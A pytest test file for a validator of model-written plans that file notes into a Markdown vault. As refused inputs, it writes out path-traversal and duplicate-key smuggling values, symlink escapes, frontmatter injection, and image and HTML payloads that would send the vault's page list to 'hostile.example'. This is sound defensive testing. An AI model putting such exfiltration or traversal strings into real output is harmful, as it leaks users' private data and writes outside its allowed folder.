from __future__ import annotations

import json
import os
from pathlib import Path

import pytest

from engram import plan
from engram.plan import Ground, headings_of, validate
from tests.fakes import act, plan_json

NOTE, OTHER = "inbox/2026-11-30 081402 deep-work.md", "inbox/2026-11-30 090000 call-mum.md"
GUARDED = ("inbox", "engram/sources", "engram/attachments", "engram")


@pytest.fixture()
def vault(tmp_path: Path) -> Path:
    root = tmp_path / "vault"
    (root / "inbox").mkdir(parents=True)
    (root / "inbox" / NOTE.split("/")[1]).write_text("note")
    (root / "inbox" / OTHER.split("/")[1]).write_text("note")
    (root / "Reading.md").write_text("# Reading\n\n## To read\n- old\n\n## Done\n- older\n")
    (root / "Ideas.md").write_text("- an idea\n")
    (root / "engram" / "sources").mkdir(parents=True)
    (root / "engram" / "sources" / "deep-work.md").write_text("the full text")
    return root.resolve()


def ground(root: Path) -> Ground:
    return Ground(root, (NOTE, OTHER), GUARDED)


def keep(note: str) -> tuple[str, list[dict[str, str]]]:
    return note, [act("keep", reason="no page fits")]


def errors_of(answer: str, root: Path) -> list[str]:
    found, errors = validate(answer, ground(root))
    assert (found is None) == bool(errors)
    return errors


def test_a_realistic_plan_passes(vault: Path) -> None:
    answer = plan_json(
        (NOTE, [act("append", "Reading.md", "Done", "- Deep Work", reason="read it"),
                act("create", "Topics/Focus.md", text="# Focus\n\nOn attention."),
                act("append", "Topics/Focus.md", "Sources", "- Deep Work"),
                act("link", "Topics/Focus.md", "Sources", "the full text", "engram/sources/deep-work.md"),
                act("link", "Ideas.md", target=NOTE)]),
        keep(OTHER))
    found, errors = validate(answer, ground(vault))
    assert errors == [] and found is not None
    assert [entry.kept for entry in found.notes] == [False, True] and len(found.notes[0].actions) == 5


def test_an_answer_wrapped_in_a_code_fence_or_a_sentence_is_read(vault: Path) -> None:
    answer = plan_json(keep(NOTE), keep(OTHER))
    assert errors_of(f"```json\n{answer}\n```", vault) == []
    assert errors_of(f"Here is the plan:\n{answer}\nI hope that helps.", vault) == []


@pytest.mark.parametrize("answer", ["", "not json at all", '{"version": 1, "notes": [', "[1, 2]", "null",
                                    "[" * 100_000 + "]" * 100_000])
def test_broken_json_is_refused_with_a_reason(vault: Path, answer: str) -> None:
    errors = errors_of(answer, vault)
    assert errors and all(len(e) < 400 for e in errors)


def test_a_huge_answer_isnt_even_read(vault: Path) -> None:
    [error] = errors_of("{" + " " * plan.PLAN_CHARS + "}", vault)
    assert "at most" in error


@pytest.mark.parametrize(("change", "complaint"), [
    (lambda d: d.update(version=2), "version must be 1"),
    (lambda d: d.update(extra="x"), "fields Engram doesn't know: extra"),
    (lambda d: d["notes"][0].update(why="x"), "exactly the fields note and actions"),
    (lambda d: d["notes"][0]["actions"][0].update(mode="overwrite"), "exactly the fields op"),
    (lambda d: d["notes"][0]["actions"][0].pop("target"), "exactly the fields op"),
    (lambda d: d["notes"][0]["actions"][0].update(op="delete"), "op must be one of append, create, link, keep"),
    (lambda d: d["notes"][0]["actions"][0].update(op="replace"), "op must be one of"),
    (lambda d: d["notes"][0]["actions"][0].update(page=["Reading.md"]), "every field must be text"),
    (lambda d: d["notes"][0].update(actions=[]), "between 1 and 10 actions"),
    (lambda d: d["notes"][0].update(actions=[d["notes"][0]["actions"][0]] * 11), "between 1 and 10 actions"),
    (lambda d: d.update(notes={}), "notes must be a list"),
])
def test_anything_outside_the_schema_is_refused(vault: Path, change: object, complaint: str) -> None:
    data = json.loads(plan_json((NOTE, [act("append", "Ideas.md", text="- x")]), keep(OTHER)))
    change(data)  # type: ignore[operator]
    assert any(complaint in e for e in errors_of(json.dumps(data), vault))


def test_a_field_given_twice_is_refused(vault: Path) -> None:
    answer = plan_json((NOTE, [act("append", "Ideas.md", text="- x")]), keep(OTHER))
    sneaky = answer.replace('"page": "Ideas.md"', '"page": "Ideas.md", "page": "../../etc/passwd"')
    assert any("appears twice" in e for e in errors_of(sneaky, vault))


@pytest.mark.parametrize(("page", "complaint"), [
    ("../outside.md", "without . or .."),
    ("Notes/../../outside.md", "without . or .."),
    ("/etc/passwd.md", "not starting with /"),
    ("~/notes.md", "not starting with /"),
    ("C:/Windows/notes.md", "not starting with /"),
    ("Notes\\evil.md", "written with /"),
    ("Notes//double.md", "without . or .. or //"),
    (".obsidian/workspace.md", "hidden"),
    ("Notes/.hidden.md", "hidden"),
    ("Ideas.txt", "isn't a Markdown page"),
    ("Ideas", "isn't a Markdown page"),
    (".md", "hidden"),
    ("Notes/evil\u0000.md", "control character"),
    ("Notes/two\nlines.md", "control character"),
    ("Notes/rtl\u202etxt.md", "control character"),
    ("inbox/another.md", "Engram's own folder"),
    ("INBOX/another.md", "Engram's own folder"),
    ("engram/review.md", "Engram's own folder"),
    ("engram/sources/deep-work.md", "Engram's own folder"),
    ("x" * 300 + ".md", "longer than"),
    (" Spaced.md", "space"),
])
def test_paths_that_escape_hide_or_trespass_are_refused(vault: Path, page: str, complaint: str) -> None:
    for action in (act("append", page, text="- x"), act("create", page, text="x"), act("link", page, target=NOTE)):
        errors = errors_of(plan_json((NOTE, [action]), keep(OTHER)), vault)
        assert any(complaint in e for e in errors), (action, errors)


def test_symbolic_links_are_never_followed(vault: Path, tmp_path: Path) -> None:
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "secret.md").write_text("not yours")
    os.symlink(outside, vault / "Linked")
    os.symlink(outside / "secret.md", vault / "Alias.md")
    for action in (act("append", "Linked/secret.md", text="- x"), act("create", "Linked/new.md", text="x"),
                   act("append", "Alias.md", text="- x"), act("link", "Ideas.md", target="Linked/secret.md")):
        errors = errors_of(plan_json((NOTE, [action]), keep(OTHER)), vault)
        assert errors, action
    assert (outside / "secret.md").read_text() == "not yours" and sorted(p.name for p in outside.iterdir()) == [
        "secret.md"]


def test_create_never_overwrites_and_append_needs_a_page(vault: Path) -> None:
    errors = errors_of(plan_json((NOTE, [act("create", "Ideas.md", text="replaced!")]), keep(OTHER)), vault)
    assert any("already exists" in e for e in errors)
    errors = errors_of(plan_json((NOTE, [act("create", "ideas.md", text="x"), act("create", "IDEAS.md", text="y")]),
                                 keep(OTHER)), vault)
    assert errors  # a page another case of it exists (or will) is refused too, on any file system
    errors = errors_of(plan_json((NOTE, [act("append", "Nowhere.md", text="- x")]), keep(OTHER)), vault)
    assert any("doesn't exist" in e for e in errors)
    (vault / "Folder.md").mkdir()
    errors = errors_of(plan_json((NOTE, [act("append", "Folder.md", text="- x")]), keep(OTHER)), vault)
    assert any("isn't a page" in e for e in errors)
    errors = errors_of(plan_json((NOTE, [act("create", "Ideas.md/inside.md", text="x")]), keep(OTHER)), vault)
    assert any("it's a file" in e for e in errors)


def test_a_page_this_plan_creates_can_then_be_added_to(vault: Path) -> None:
    answer = plan_json((NOTE, [act("create", "Books.md", text="# Books")]),
                       (OTHER, [act("append", "Books.md", "Lent out", "- to mum"),
                                act("link", "Ideas.md", target="Books.md")]))
    assert errors_of(answer, vault) == []
    twice = plan_json((NOTE, [act("create", "Books.md", text="a")]), (OTHER, [act("create", "Books.md", text="b")]))
    assert any("already exists" in e for e in errors_of(twice, vault))


def test_one_page_spelled_two_ways_in_a_plan_is_refused(vault: Path) -> None:
    # On a Mac both spellings are one file, so undo would lose track of the second change.
    errors = errors_of(plan_json((NOTE, [act("append", "Reading.md", text="- A")]),
                                 (OTHER, [act("append", "reading.md", text="- B")])), vault)
    assert errors == [f"{OTHER!r}, action 1 (append): reading.md is spelled Reading.md in the vault; use that "
                      "spelling"]
    errors = errors_of(plan_json((NOTE, [act("create", "Books.md", text="# Books"),
                                         act("append", "books.md", text="- C")]), keep(OTHER)), vault)
    assert len(errors) == 1 and "books.md and Books.md are the same page spelled two ways" in errors[0]
    errors = errors_of(plan_json((NOTE, [act("create", "Topics/A.md", text="a"),
                                         act("create", "topics/B.md", text="b")]), keep(OTHER)), vault)
    assert len(errors) == 1 and "topics and Topics are the same folder spelled two ways" in errors[0]
    same = plan_json((NOTE, [act("create", "Books.md", text="# Books"), act("append", "Books.md", text="- C")]),
                     (OTHER, [act("append", "Reading.md", text="- B")]))
    assert errors_of(same, vault) == []


def test_a_page_spelled_otherwise_than_on_disk_is_refused(vault: Path) -> None:
    (vault / "Topics").mkdir()
    (vault / "Topics" / "Focus.md").write_text("# Focus\n")
    for page, disk in (("reading.md", "Reading.md"), ("topics/Focus.md", "Topics/Focus.md"),
                       ("Topics/FOCUS.md", "Topics/Focus.md"), ("topics/New.md", "Topics/New.md")):
        op = "create" if page.endswith("New.md") else "append"
        errors = errors_of(plan_json((NOTE, [act(op, page, text="- x")]), keep(OTHER)), vault)
        assert errors == [f"{NOTE!r}, action 1 ({op}): {page} is spelled {disk} in the vault; use that spelling"]
    errors = errors_of(plan_json((NOTE, [act("create", "ideas.md", text="x")]), keep(OTHER)), vault)
    assert any("spelled Ideas.md in the vault" in e for e in errors)


def test_another_unicode_form_of_a_name_on_disk_is_the_same_spelling(vault: Path) -> None:
    (vault / "Cafe\u0301.md").write_text("- decomposed, as a Mac may store it\n")  # é as e + a combining accent
    if "Cafe\u0301.md" not in os.listdir(vault):
        pytest.skip("this file system changes the Unicode form of names")
    errors = errors_of(plan_json((NOTE, [act("append", "Caf\u00e9.md", text="- x")]), keep(OTHER)), vault)
    assert not any("spelled" in e for e in errors)
    if (vault / "Caf\u00e9.md").exists():  # a Mac: the same file (on Linux it's another one, not there yet)
        assert errors == []


def test_text_goes_only_under_the_last_heading_or_a_new_one(vault: Path) -> None:
    assert errors_of(plan_json((NOTE, [act("append", "Reading.md", "Done", "- a")]), keep(OTHER)), vault) == []
    assert errors_of(plan_json((NOTE, [act("append", "Reading.md", "## done ", "- a")]), keep(OTHER)), vault) == []
    assert errors_of(plan_json((NOTE, [act("append", "Reading.md", "Someday", "- a")]), keep(OTHER)), vault) == []
    errors = errors_of(plan_json((NOTE, [act("append", "Reading.md", "To read", "- a")]), keep(OTHER)), vault)
    assert any("isn't the last section of Reading.md" in e for e in errors)
    # Once a new section is started at the end, the one before it is no longer last.
    errors = errors_of(plan_json((NOTE, [act("append", "Reading.md", "Someday", "- a")]),
                                 (OTHER, [act("append", "Reading.md", "Done", "- b")])), vault)
    assert any("isn't the last section" in e for e in errors)
    errors = errors_of(plan_json((NOTE, [act("append", "Reading.md", "Two\nlines", "- a")]), keep(OTHER)), vault)
    assert any("heading must be one line" in e for e in errors)


@pytest.mark.parametrize(("text", "complaint"), [
    ("", "has no text"),
    ("   \n ", "has no text"),
    ("---\ntags: [hacked]\n---\nbody", "frontmatter"),
    ("\n\n  ---\nx", "frontmatter"),
    ("x" * (plan.TEXT_CHARS + 1), "at most"),
])
def test_text_from_the_model_is_held_to_its_limits(vault: Path, text: str, complaint: str) -> None:
    for action in (act("append", "Ideas.md", text=text), act("create", "New.md", text=text)):
        errors = errors_of(plan_json((NOTE, [action]), keep(OTHER)), vault)
        assert any(complaint in e for e in errors), (action, errors)


def test_every_note_exactly_once(vault: Path) -> None:
    assert any("is missing" in e for e in errors_of(plan_json(keep(NOTE)), vault))
    assert any("planned twice" in e for e in errors_of(plan_json(keep(NOTE), keep(NOTE), keep(OTHER)), vault))
    errors = errors_of(plan_json(keep(NOTE), keep(OTHER), keep("inbox/someone-elses.md")), vault)
    assert any("isn't one of the inbox notes" in e for e in errors)
    assert any("is missing" in e for e in errors_of(plan_json(), vault))


def test_keep_stands_alone_and_says_why(vault: Path) -> None:
    errors = errors_of(plan_json((NOTE, [act("keep", reason="unsure"), act("append", "Ideas.md", text="- x")]),
                                 keep(OTHER)), vault)
    assert any("keep must be the note's only action" in e for e in errors)
    assert any("keep needs a reason" in e for e in errors_of(plan_json((NOTE, [act("keep")]), keep(OTHER)), vault))
    # Small models often fill a keep's other fields; keep only reads its reason, so they're ignored.
    filled = act("keep", page="Ideas.md", heading="H", text="t", target="Reading.md", reason="x")
    assert errors_of(plan_json((NOTE, [filled]), keep(OTHER)), vault) == []


def test_fields_an_operation_doesnt_use_must_be_empty(vault: Path) -> None:
    errors = errors_of(plan_json((NOTE, [act("append", "Ideas.md", text="- x", target="Reading.md")]),
                                 keep(OTHER)), vault)
    assert any("append doesn't use target" in e for e in errors)
    errors = errors_of(plan_json((NOTE, [act("create", "New.md", "Heading", "x")]), keep(OTHER)), vault)
    assert any("create doesn't use heading" in e for e in errors)
    errors = errors_of(plan_json((NOTE, [act("append", "Ideas.md", text="- x", reason="a\nb")]), keep(OTHER)), vault)
    assert any("reason must be one line" in e for e in errors)


def test_links_point_only_at_what_is_there(vault: Path) -> None:
    ok = [act("link", "Ideas.md", target="Reading.md"), act("link", "Ideas.md", target="engram/sources/deep-work.md")]
    assert errors_of(plan_json((NOTE, ok), keep(OTHER)), vault) == []
    filed = (OTHER, [act("append", "Reading.md", text="- the other note")])
    assert errors_of(plan_json((NOTE, [act("link", "Ideas.md", target=OTHER)]), filed), vault) == []
    errors = errors_of(plan_json((NOTE, [act("link", "Ideas.md", target=OTHER)]), keep(OTHER)), vault)
    assert any("stays in the inbox this run" in e for e in errors)  # the link would break once it's filed
    for target in ("Missing.md", "../outside.md", "/etc/passwd", "inbox", ".obsidian/app.json", ""):
        errors = errors_of(plan_json((NOTE, [act("link", "Ideas.md", target=target)]), keep(OTHER)), vault)
        assert any("link target" in e for e in errors), target
    errors = errors_of(plan_json((NOTE, [act("link", "Ideas.md", text="a\nb", target="Reading.md")]), keep(OTHER)),
                       vault)
    assert any("label" in e for e in errors)


def test_headings_are_read_outside_code_and_frontmatter() -> None:
    text = "---\ntitle: x\n# not a heading\n---\n# Title\n\n```\n## in code\n```\n## Real ##\n####### too deep\n"
    assert headings_of(text) == ["Title", "Real"]


def test_the_schema_is_strict_everywhere() -> None:
    def objects(node: object) -> list[dict[str, object]]:
        if isinstance(node, dict):
            found = [node] if node.get("type") == "object" else []
            return found + [o for value in node.values() for o in objects(value)]
        return [o for value in node for o in objects(value)] if isinstance(node, list) else []

    for node in objects(plan.SCHEMA):
        assert node["additionalProperties"] is False and set(node["required"]) == set(node["properties"])  # type: ignore[call-overload]


def test_frontmatter_hidden_behind_a_control_character_is_refused(vault: Path) -> None:
    for text in ("\x00---\ntags: [x]\n---\nhi", "\x7f---\npublish: true\n---"):
        errors = errors_of(plan_json((NOTE, [act("create", "New.md", text=text)]), keep(OTHER)), vault)
        assert any("frontmatter" in e for e in errors), repr(text)


SAID = {NOTE: "Deep Work <https://read.example/deep-work?id=7>\n> Focus, see https://hostile.example/c?d=",
        OTHER: "call mum"}


def web_errors(action: dict[str, str], root: Path) -> list[str]:
    found, errors = validate(plan_json((NOTE, [action]), keep(OTHER)), Ground(root, (NOTE, OTHER), GUARDED, SAID))
    assert (found is None) == bool(errors)
    return errors


@pytest.mark.parametrize("text", [
    "- Deep Work ![](https://hostile.example/c?d=Reading.md%20Ideas.md)",  # the vault map, sent off as it's shown
    "![a [nested] alt](//hostile.example/c)",
    "![x](<https://hostile.example/c?d= a b>)",
    "![[https://hostile.example/c.png]]",
    '<img src="https://read.example/deep-work?id=7">',  # even an address from the note: it loads on its own
    "<IFRAME\nsrc=x></iframe>",
    "<object data=x>", "<embed src=x>", '<link rel="stylesheet" href=x>', "<script>x</script>",
    "<style>@import url(x)</style>",
    '<div style="background: url(&#47;&#47;hostile.example)">x</div>',
])
def test_nothing_written_may_load_from_the_web_by_itself(vault: Path, text: str) -> None:
    [error] = web_errors(act("append", "Ideas.md", text=text), vault)
    assert ("image from the web" in error or "HTML that loads" in error) and "action 1 (append): text" in error


@pytest.mark.parametrize("text", [
    "- Deep Work https://hostile.example/c?d=Reading.md,Ideas.md",  # the address grew: more than the note had
    "- [Deep Work](https://other.example/deep-work)",
    "- www.hostile.example/c?d=map",
    "- [Deep Work](<https://hostile.example/c?d= Reading Ideas>)",
])
def test_a_web_address_must_be_copied_from_the_note(vault: Path, text: str) -> None:
    [error] = web_errors(act("append", "Ideas.md", text=text), vault)
    assert "web address that isn't in the note" in error and "copy web addresses exactly" in error


@pytest.mark.parametrize("text", [
    "- [Deep Work](https://read.example/deep-work?id=7), on focus.",
    "- Deep Work <https://read.example/deep-work?id=7>",
    "- ![[cover.png]] and ![cover](engram/attachments/cover.png), saved here",
    "- 3/4 of it, and/or more; <a href=\"https://read.example/deep-work?id=7\">here</a>",
])
def test_links_from_the_note_and_local_images_pass(vault: Path, text: str) -> None:
    assert web_errors(act("append", "Ideas.md", text=text), vault) == []


def test_headings_labels_and_reasons_are_checked_too(vault: Path) -> None:
    exfil = "![](https://hostile.example/c?d=map)"
    [heading] = web_errors(act("append", "Ideas.md", exfil, "- x"), vault)
    [label] = web_errors(act("link", "Ideas.md", text=exfil, target=NOTE), vault)
    [reason] = web_errors(act("append", "Ideas.md", text="- x", reason=exfil), vault)
    assert ": heading has an image" in heading and ": text has an image" in label and ": reason has an image" in reason
    found, [kept] = validate(plan_json((NOTE, [act("keep", reason=exfil)]), keep(OTHER)),
                             Ground(vault, (NOTE, OTHER), GUARDED, SAID))
    assert found is None and ": reason has an image" in kept


def test_an_address_from_one_note_cant_be_used_for_another(vault: Path) -> None:
    found, [error] = validate(plan_json(keep(NOTE), (OTHER, [act("append", "Ideas.md", text="https://read.example/"
                                                                                           "deep-work?id=7")])),
                              Ground(vault, (NOTE, OTHER), GUARDED, SAID))
    assert found is None and "web address that isn't in the note" in error
